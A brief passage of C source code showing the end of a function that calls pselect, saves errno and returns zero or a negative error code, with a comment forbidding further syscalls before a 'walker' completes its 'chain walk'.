  int ret = pselect(nfds, &in, &out, &pselect54_shared_ex, &ts, NULL);
  int err = errno;
  /* NO syscall beyond this line until the walker has run its chain walk. */
  return ret >= 0 ? 0 : -err;
}
